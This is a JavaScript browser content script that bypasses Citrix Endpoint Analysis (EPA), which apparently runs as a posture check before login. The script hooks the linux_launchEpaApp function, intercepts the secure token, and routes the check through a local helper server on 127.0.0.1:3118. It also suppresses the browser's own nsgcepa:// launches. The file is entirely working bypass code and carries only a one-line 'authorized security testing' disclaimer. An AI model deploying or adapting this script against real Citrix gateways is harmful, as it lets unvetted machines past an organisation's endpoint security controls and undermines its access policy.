// Citrix EPA Bypass - Content Script (runs in MAIN world at document_start)
// Uses Object.defineProperty trap to hook linux_launchEpaApp the instant
// nsg-epa.js defines it — eliminates the polling race condition.
// For authorized security testing only.

(function () {
  "use strict";

  var EPA_SERVER = "http://127.0.0.1:3118";
  var log = function () {
    var args = ["[EPA-Bypass]"];
    for (var i = 0; i < arguments.length; i++) args.push(arguments[i]);
    console.log.apply(console, args);
  };

  log("Loaded on", location.href);

  function launchViaTool(secureToken, correlationId) {
    var url = "nsgcepa://nsgcepa";
    if (secureToken) {
      url += "/" + document.location.host + "/" + secureToken + "/";
      try {
        if (typeof appendEpaV2Params === "function")
          url = appendEpaV2Params(url, correlationId);
      } catch (e) {}
    }
    log("Launching nsgcepa via EPA server:", url.substring(0, 80));

    var img = new Image();
    img.onload = function () {
      log("EPA server launched nsgcepa (height=" + img.height + ")");
    };
    img.onerror = function () {
      log("EPA server unreachable, falling back to protocol handler");
      try {
        window.location = url;
      } catch (e) {}
    };
    img.src =
      EPA_SERVER +
      "/launch?url=" +
      encodeURIComponent(url) +
      "&t=" +
      Math.random();

    // Start pluginResults polling for EPA-as-factor
    if (secureToken) {
      try {
        if (
          typeof util !== "undefined" &&
          typeof util.pluginResults === "function"
        ) {
          log("Starting pluginResults polling");
          util.pluginResults();
        }
      } catch (e) {}
    }

    // Start localhost channel for regular PreAuth EPA
    try {
      if (
        typeof util !== "undefined" &&
        (!util.useOnlyNSproxyComm || !secureToken)
      ) {
        log("Starting localhost channel");
        window.linux_portNo = window.linux_startportNo || 3118;
        window.linux_count = 0;
        if (typeof window.linux_startChannel === "function") {
          util.timers.push(setTimeout(window.linux_startChannel, 2500));
        }
      }
    } catch (e) {}
  }

  // --- Property trap: hook the function the instant nsg-epa.js defines it ---

  var _origLaunch = undefined;
  var _hookedLaunch = undefined;

  Object.defineProperty(window, "linux_launchEpaApp", {
    configurable: true,
    enumerable: true,
    get: function () {
      return _hookedLaunch || _origLaunch;
    },
    set: function (fn) {
      if (typeof fn === "function" && fn !== _hookedLaunch) {
        log("Trapped linux_launchEpaApp definition");
        _origLaunch = fn;
        _hookedLaunch = function hookedLaunchEpa(secureToken, correlationId) {
          log(
            "Intercepted linux_launchEpaApp",
            secureToken
              ? "token=" + secureToken.length + "chars"
              : "no-token"
          );
          launchViaTool(secureToken, correlationId);
        };
      } else {
        _origLaunch = fn;
      }
    },
  });

  log("Property trap installed for linux_launchEpaApp");

  // --- Also intercept iframe.src = "nsgcepa://..." (Firefox codepath) ---

  var origCreateElement = document.createElement.bind(document);
  document.createElement = function (tag) {
    var el = origCreateElement(tag);
    if (tag.toLowerCase() === "iframe") {
      var origSrcDesc = Object.getOwnPropertyDescriptor(
        HTMLIFrameElement.prototype,
        "src"
      );
      if (origSrcDesc && origSrcDesc.set) {
        Object.defineProperty(el, "src", {
          configurable: true,
          enumerable: true,
          get: function () {
            return origSrcDesc.get.call(this);
          },
          set: function (val) {
            if (typeof val === "string" && val.indexOf("nsgcepa://") === 0) {
              log("Blocked iframe nsgcepa:// navigation:", val.substring(0, 60));
              return;
            }
            return origSrcDesc.set.call(this, val);
          },
        });
      }
    }
    return el;
  };
})();
